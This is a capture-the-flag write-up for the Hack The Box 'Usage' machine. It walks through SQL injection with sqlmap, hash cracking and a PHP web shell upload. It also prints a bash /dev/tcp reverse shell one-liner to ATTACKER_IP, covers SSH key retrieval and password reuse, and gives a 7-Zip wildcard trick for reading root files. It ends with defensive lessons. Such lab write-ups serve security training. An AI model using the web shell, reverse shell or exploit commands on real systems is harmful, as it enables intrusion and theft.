# Hack The Box – Usage Write-up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Usage  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial Access:** SQL Injection → Password Cracking → Remote Code Execution  
**Privilege Escalation:** Credential Reuse → 7-Zip Wildcard Abuse

## 1. Introduction

Usage is an easy-rated Linux machine on Hack The Box. The attack begins with a web application that exposes a password reset functionality vulnerable to SQL injection.

By exploiting this vulnerability, it is possible to retrieve database information, including an administrator password hash. After cracking the hash, we can access the administrative interface and exploit a vulnerable file upload feature to execute commands on the server.

The initial shell runs as `dash`. Further enumeration reveals an SSH private key and monitoring configuration containing credentials for another user, `xander`.

Finally, a sudo-enabled management utility provides access to a backup operation that uses an unsafe wildcard with 7-Zip. Abusing this behavior allows us to retrieve the root flag.

## 2. Environment Setup

First, I configured the target and attacker VPN addresses.

Attacker machine:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ export TARGET_IP='<TARGET_IP>'

┌──(iamwhoiam㉿stp369)-[~]
└─$ export ATTACKER_IP='<ATTACKER_VPN_IP>'
```

Check the VPN interface:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ ip -br addr show tun0
```

Add the target hostname to `/etc/hosts`:

```bash
┌──(iamwhoiam㉿stp369)-[~]
└─$ echo "$TARGET_IP usage.htb" | sudo tee -a /etc/hosts
```

## 3. Reconnaissance

### 3.1 Initial Nmap Scan

I started with a basic Nmap scan to identify accessible ports.

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sudo nmap "$TARGET_IP" -oA nmap/initial
```

The scan identified two open ports:

| Port | Service |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |

Next, I performed service and default-script detection:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sudo nmap -sC -sV -p22,80 "$TARGET_IP" -oA nmap/services
```

The results revealed:

- SSH: OpenSSH 8.9p1 Ubuntu
- HTTP: Nginx 1.18.0 Ubuntu

The HTTP service redirected requests to `usage.htb`, confirming that the virtual hostname needed to be configured.

## 4. Web Application Enumeration

### 4.1 Exploring usage.htb

I opened the website in Firefox:

```text
http://usage.htb
```

The application presented a login page with an option to register a new account.

There was also a password recovery feature, which became particularly interesting during further testing.

The navigation bar contained an Admin link pointing to another hostname:

```text
admin.usage.htb
```

I added this hostname to the hosts file:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ echo "$TARGET_IP admin.usage.htb" | sudo tee -a /etc/hosts
```

The administrative subdomain also displayed a login interface.

At this stage, I had identified two important application components:

- `usage.htb` – Main website
- `admin.usage.htb` – Administrative interface

## 5. Initial Access – SQL Injection

### 5.1 Testing the Password Reset Functionality

I started examining the password recovery form on the main website.

Using Burp Suite, I intercepted the POST request generated when submitting an email address.

I saved the captured request into a file named `forget-password` for further testing.

The email parameter appeared to be vulnerable to SQL injection.

To investigate, I initially used sqlmap with the captured request:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sqlmap -r forget-password --batch -p email --threads 10
```

The initial scan encountered several HTTP 500 errors and did not successfully identify the injection.

However, manual testing suggested that the parameter was vulnerable.

I therefore increased the testing level and risk:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sqlmap -r forget-password \
  --batch -p email --threads 10 --level 5 --risk 3
```

This time, sqlmap successfully identified two injection techniques:

**Boolean-based blind SQL injection**

```text
AND boolean-based blind - WHERE or HAVING clause
```

**Time-based blind SQL injection**

```text
MySQL < 5.0.12 AND time-based blind
```

This confirmed that the password reset functionality could be used to extract database information.

### 5.2 Enumerating Databases

With the injection confirmed, I asked sqlmap to enumerate the available databases:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sqlmap -r forget-password \
  --batch -p email --threads 10 \
  --level 5 --risk 3 --dbs
```

Three databases were returned:

```text
information_schema
performance_schema
usage_blog
```

The `usage_blog` database appeared to contain the application's user information.

### 5.3 Enumerating Database Tables

I listed the tables inside `usage_blog`:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sqlmap -r forget-password \
  --batch -p email --threads 10 \
  --level 5 --risk 3 \
  -D usage_blog --tables
```

Among the results, two tables were particularly interesting:

```text
admin_users
users
```

The `admin_users` table likely stored credentials for the administrative interface.

### 5.4 Extracting Administrator Information

I dumped the contents of `admin_users`:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ sqlmap -r forget-password \
  --batch -p email --threads 10 \
  --level 5 --risk 3 \
  -D usage_blog -T admin_users --dump
```

The database returned an administrator account:

```text
Username: admin

Password Hash:
$2y$10$ohq2kLpBH/ri.P5wR0P3UOmc24Ydvl9DA9H1S6ooOMgH5xVfUPrL2
```

The password was stored using bcrypt.

## 6. Cracking the Administrator Password

I saved the extracted hash into a file named `hash` and used Hashcat with the RockYou wordlist.

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ hashcat -m 3200 hash /usr/share/wordlists/rockyou.txt
```

Hashcat successfully recovered the password:

```text
$2y$10$ohq2kLpBH/ri.P5wR0P3UOmc24Ydvl9DA9H1S6ooOMgH5xVfUPrL2:whatever1
```

The administrator credentials were now:

```text
Username: admin
Password: whatever1
```

## 7. Remote Code Execution – Admin Panel

### 7.1 Accessing the Administrative Interface

I returned to the browser and opened:

```text
http://admin.usage.htb
```

Using the recovered credentials, I successfully logged into the administrative dashboard.

While examining the interface, I noticed that the application was using Laravel Admin.

Further research identified a vulnerability affecting its file upload functionality.

### 7.2 Identifying CVE-2023-24249

The vulnerability is documented here:

https://flyd.uk/post/cve-2023-24249/

The issue involves improper handling of uploaded filenames, which can allow an attacker to upload a PHP file through the image upload functionality.

The important part of the exploitation process is manipulating the filename extension so that the server accepts the PHP payload.

### 7.3 Preparing the PHP Web Shell

I created a simple PHP web shell:

```php
<?php
$cmd = $_GET['cmd'];
system($cmd);
?>
```

The purpose of this script is to execute commands supplied through the `cmd` parameter.

Initially, I uploaded the file with a `.jpg` extension:

```text
webshell.jpg
```

After the initial upload, I repeated the upload using a filename containing an additional PHP extension:

```text
webshell.jpg.php
```

The multipart upload included:

```http
Content-Disposition: form-data; name="avatar"; filename="webshell.jpg.php"
Content-Type: image/jpeg

<?php
$cmd = $_GET['cmd'];
system($cmd);
?>
```

The application accepted the manipulated filename.

### 7.4 Accessing the Uploaded Web Shell

After uploading the file, I inspected the avatar upload location to identify where the application stored it.

The resulting web shell was accessible at:

```text
http://admin.usage.htb/uploads/images/webshell.jpg.php
```

I tested command execution using:

```text
http://admin.usage.htb/uploads/images/webshell.jpg.php?cmd=whoami
```

The response confirmed command execution as:

```text
dash
```

This provided the initial command execution required to obtain a reverse shell.

### 7.5 Establishing a Reverse Shell

I started a Netcat listener on the attacker machine:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ nc -lvnp 9001
```

Then I triggered the reverse shell through the uploaded web shell:

```text
http://admin.usage.htb/uploads/images/webshell.jpg.php?cmd=bash%20-c%20%22/bin/bash%20-i%20%3E%26%20/dev/tcp/ATTACKER_IP/9001%200%3E%261%22
```

Replace `ATTACKER_IP` in the URL with the actual VPN address.

The Netcat listener received a connection from the target.

```text
dash@usage:/var/www/html/project_admin/public/uploads/images$
```

The shell was running as `dash`.

### 7.6 Improving Shell Interaction

The initial reverse shell was not fully interactive.

I upgraded it using Python's PTY functionality:

```bash
dash@usage:~$ script /dev/null -c bash
```

Then I suspended the Netcat session using `Ctrl+Z` and configured the attacker terminal:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ stty raw -echo; fg
```

After pressing Enter, the shell became more usable.

## 8. Obtaining SSH Access as dash

During enumeration of the `dash` home directory, I discovered an `.ssh` directory containing an SSH private key.

Instead of continuing with the unstable reverse shell, I decided to retrieve the key and establish a direct SSH connection.

### 8.1 Starting a Temporary HTTP Server

On the target machine, I navigated to the SSH directory:

```bash
dash@usage:~$ cd ~/.ssh
dash@usage:~/.ssh$ ls -la
```

I started a temporary Python HTTP server:

```bash
dash@usage:~/.ssh$ python3 -m http.server 8000
```

### 8.2 Downloading the Private Key

On my attacker machine, I downloaded the key:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ curl -f "http://$TARGET_IP:8000/id_rsa" -o id_rsa
```

I restricted the key permissions:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ chmod 400 id_rsa
```

Then I connected to the target through SSH:

```bash
┌──(iamwhoiam㉿stp369)-[~/HTB/Usage]
└─$ ssh -i id_rsa dash@"$TARGET_IP"
```

The connection succeeded, providing a stable SSH session as `dash`.

### 8.3 Retrieving the User Flag

I checked the home directory:

```bash
dash@usage:~$ ls -la
```

The user flag was available:

```bash
dash@usage:~$ cat user.txt
```

## 9. Lateral Movement – dash to xander

### 9.1 Inspecting Hidden Configuration Files

After obtaining SSH access, I inspected the hidden files in the `dash` home directory.

```bash
dash@usage:~$ ls -la
```

One particularly interesting file was:

```text
.monitrc
```

Monit is a monitoring utility that can monitor system processes and services.

I inspected its configuration:

```bash
dash@usage:~$ cat ~/.monitrc
```

The file contained the following configuration:

```text
# Monitoring Interval in Seconds
set daemon 60

# Enable Web Access
set httpd port 2812
     use address 127.0.0.1
     allow admin:3nc0d3d_pa$$w0rd
```

The configuration exposed a password:

```text
3nc0d3d_pa$$w0rd
```

I tested whether this password was reused by another local account.

### 9.2 Switching to xander

I attempted to switch to the `xander` account:

```bash
dash@usage:~$ su xander
```

After entering the recovered password, the account switch succeeded.

I verified the new identity:

```bash
xander@usage:~$ whoami
xander
```

This provided access to the `xander` account.

## 10. Privilege Escalation – xander to root

### 10.1 Checking Sudo Permissions

As `xander`, I checked the available sudo privileges:

```bash
xander@usage:~$ sudo -l
```

The output showed:

```text
User xander may run the following commands on usage:

(ALL : ALL) NOPASSWD: /usr/bin/usage_management
```

This meant that `xander` could execute the `usage_management` program as root without entering a password.

### 10.2 Inspecting usage_management

I executed the program to understand its functionality:

```bash
xander@usage:~$ sudo /usr/bin/usage_management
```

The application presented three options:

```text
Choose an option:

1. Project Backup
2. Backup MySQL data
3. Reset admin password

Enter your choice (1/2/3):
```

The first option performed a backup of the web application directory.

The second option handled MySQL backups, while the third option reset the administrator password.

The backup functionality looked particularly interesting because it operated with root privileges.

### 10.3 Understanding the Backup Function

I inspected the binary using the `strings` utility:

```bash
xander@usage:~$ strings /usr/bin/usage_management
```

Among the output, I found the command used for the project backup:

```bash
/usr/bin/7za a /var/backups/project.zip -tzip -snl -mmt -- *
```

This revealed an important security issue.

The command uses a wildcard (`*`) to select files in the current working directory.

When 7-Zip processes specially named files, its handling of `@`-prefixed list-file arguments can introduce unintended file access.

Because the backup utility executes with root privileges, this behavior can be abused to expose files that the `xander` account cannot normally read.

### 10.4 Understanding the 7-Zip Wildcard Issue

The relevant behavior is documented in HackTricks under Linux wildcard privilege escalation techniques.

The important detail is that 7-Zip interprets arguments beginning with `@` as references to file lists.

By creating a specially named file and a symbolic link, we can influence how the backup operation processes its arguments.

In this case, the goal was to retrieve the contents of:

```text
/root/root.txt
```

### 10.5 Preparing the Files

I navigated to the directory used by the backup operation:

```bash
xander@usage:~$ cd /var/www/html
```

I created the specially named file:

```bash
xander@usage:/var/www/html$ touch @root.txt
```

Next, I created a symbolic link pointing to the root flag:

```bash
xander@usage:/var/www/html$ ln -s /root/root.txt root.txt
```

The directory now contained the entries required for the wildcard-based argument handling.

### 10.6 Triggering the Backup

I executed the management utility with root privileges:

```bash
xander@usage:/var/www/html$ sudo /usr/bin/usage_management
```

When the menu appeared, I selected the first option:

```text
Choose an option:

1. Project Backup
2. Backup MySQL data
3. Reset admin password

Enter your choice (1/2/3): 1
```

The backup process started and invoked 7-Zip.

During processing, the specially crafted filenames caused the root flag contents to appear in the program's output.

The important result was the disclosure of the contents of:

```text
/root/root.txt
```
![](images/2.png)

## 11. Complete Attack Path

The full exploitation chain can be summarized as follows:

1. Nmap identified SSH and HTTP services.
2. The website exposed a password reset functionality.
3. SQL injection was discovered in the email parameter.
4. Sqlmap extracted the administrator's bcrypt password hash.
5. Hashcat recovered the password `whatever1`.
6. The credentials provided access to `admin.usage.htb`.
7. A vulnerable Laravel Admin upload functionality enabled PHP command execution.
8. A reverse shell was obtained as `dash`.
9. An SSH private key was recovered from `/home/dash/.ssh`.
10. The `.monitrc` configuration exposed another password.
11. Password reuse allowed access to `xander`.
12. The sudo-enabled `usage_management` utility exposed an unsafe 7-Zip backup operation.
13. Wildcard abuse resulted in disclosure of the root flag.

## 12. Security Lessons

**SQL Injection:** User-controlled parameters must be handled through parameterized database queries. Password reset functionality should receive the same security attention as login functionality.

**Password Storage:** Password hashes should use strong password hashing algorithms, and administrators should use unique, sufficiently strong passwords.

**File Upload Validation:** Applications must validate uploaded file content and filenames rather than relying only on MIME types or extensions.

**SSH Key Security:** Private keys should be protected with appropriate filesystem permissions and should never be exposed to unauthorized users.

**Credential Reuse:** Passwords found in configuration files should not automatically provide access to other system accounts. Every account should have unique credentials.

**Sudo Permissions:** Root-executable utilities should be carefully reviewed, especially when they process user-controlled files or arguments.

**Wildcard Expansion:** Shell wildcards can behave unexpectedly when filenames contain special characters. Privileged scripts should use safe argument handling and avoid executing archive commands over uncontrolled directories.

## 13. Conclusion

Usage demonstrates a multi-stage Linux compromise involving SQL injection, password cracking, authenticated remote code execution and privilege escalation.

The initial foothold came from the vulnerable password recovery functionality, which exposed an administrator password hash. After gaining access to the administrative panel, a file upload vulnerability provided command execution as `dash`.

Further enumeration revealed credentials in a monitoring configuration file, allowing movement to `xander`.

Finally, an unsafe 7-Zip backup operation running through a sudo-enabled management utility exposed the root flag.

Overall, Usage highlights how insecure database queries, weak credential management, unsafe file uploads and poorly configured privileged utilities can combine to compromise an entire Linux system.
